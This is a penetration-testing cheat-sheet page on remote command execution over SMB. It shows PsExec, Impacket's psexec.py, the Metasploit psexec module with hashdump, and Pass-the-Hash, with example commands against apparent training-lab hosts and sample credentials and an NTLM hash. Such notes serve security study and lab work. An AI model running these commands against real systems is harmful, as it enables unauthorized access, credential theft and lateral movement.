---
icon: network-wired
description: SMB remote command execution with PsExec, Impacket psexec.py, Metasploit, and Pass-the-Hash.
layout:
  description:
    visible: false
---

# PsExec (SMB Tool)

> **PsExec** is a tool in Microsoft's Sysinternals suite, used to run commands or programs remotely on Windows computers. It allows interactive or background access to a remote machine, often with elevated privileges, without the need to physically connect or use an RDP client. This is particularly useful for network administration, security testing or task automation.

If the following message appears:

> "Signing enabled but not required"

<figure><img src="../../.gitbook/assets/{134CB1AB-2795-486E-8AE1-AE6DF5B80868}.png" alt="" width="563"><figcaption></figcaption></figure>

* This means authentication can occur without signature verification. Insecure communication may be possible, enabling authentication-related abuse.

### **PsExec.py**

Here is an example command to get an interactive shell with administrative privileges:

```bash
psexec.py <domain>/<user>:<password>@<ip_address> cmd.exe
```

```bash
psexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100 cmd.exe
```

<figure><img src="../../.gitbook/assets/image (2104).png" alt=""><figcaption></figcaption></figure>

### **Remote execution of commands**

Allows you to launch commands or scripts directly on a remote machine, without opening a user session.

```bash
psexec \\<ip_address> -u <user> -p <password> <command>
```

```bash
psexec \\192.168.1.100 -u Administrator -p Password123 cmd /c "ipconfig /all"
```

### **Remote file upload**

PsExec allows you to copy a local file to the remote machine before executing it.

```bash
psexec \\<ip_address> -c <file_path>
```

```bash
psexec.py \\192.168.1.100 -c C:\path\to\my_file.exe
```

## Metasploit

**Using Metasploit to exploit SMB with PsExec**

1. Launch Metasploit with the **exploit module/windows/smb/psexec** :

```bash
use exploit/windows/smb/psexec
set RHOSTS demo.ine.local
set SMBUser Administrator
set SMBPass qwertyuiop
exploit
```

<figure><img src="../../.gitbook/assets/{5ED4E413-5254-419B-8A1F-A1F3A64FE137}.png" alt=""><figcaption></figcaption></figure>

After successfully gaining access, it is possible to "dump" the password hashes:

```bash
hashdump
```

<figure><img src="../../.gitbook/assets/{236A0A77-CDC7-40C4-8C79-392823E8481D}.png" alt=""><figcaption></figcaption></figure>

### **Pass-the-Hash - PsExec**

PsExec can also be used for Pass-the-Hash by providing an NTLM hash instead of a password. This can provide administrative access when the hash belongs to a privileged account:

```bash
psexec.py <domain>/<user>@<ip_address> -hashes :<ntlm_hash>
```

```bash
psexec.py WORKGROUP/Administrator@10.10.10.63 -hashes :e0fb1fb85756c24235ff238cbe81fe00
```

<figure><img src="../../.gitbook/assets/image (894).png" alt=""><figcaption></figcaption></figure>
